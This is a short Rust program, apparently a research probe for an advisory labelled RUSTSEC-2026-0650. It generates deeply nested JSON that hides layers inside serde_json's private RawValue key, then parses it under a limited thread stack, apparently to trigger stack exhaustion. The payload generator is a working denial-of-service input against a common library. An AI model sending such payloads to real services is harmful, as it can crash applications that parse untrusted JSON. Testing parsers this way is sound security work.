// The control of the probe: the input of RUSTSEC-2026-0650 on the reader of `serde_json::Value` itself.
fn payload(layers: usize) -> String {
    let mut nested = "1".to_string();
    for _ in 0..layers {
        let text = format!("{}{nested}{}", "[".repeat(120), "]".repeat(120)).replace('\\', "\\u005c").replace('"', "\\u0022");
        nested = format!(r#"{{"$serde_json::private::RawValue":"{text}"}}"#);
    }
    nested
}
fn main() {
    let n: usize = std::env::args().nth(1).unwrap().parse().unwrap();
    let p = payload(n);
    let t = std::thread::Builder::new().stack_size(2 << 20).spawn(move || serde_json::from_str::<serde_json::Value>(&p).map(|_| ()).map_err(|e| e.to_string())).unwrap();
    println!("layers {n}: {:?}", t.join().unwrap());
}
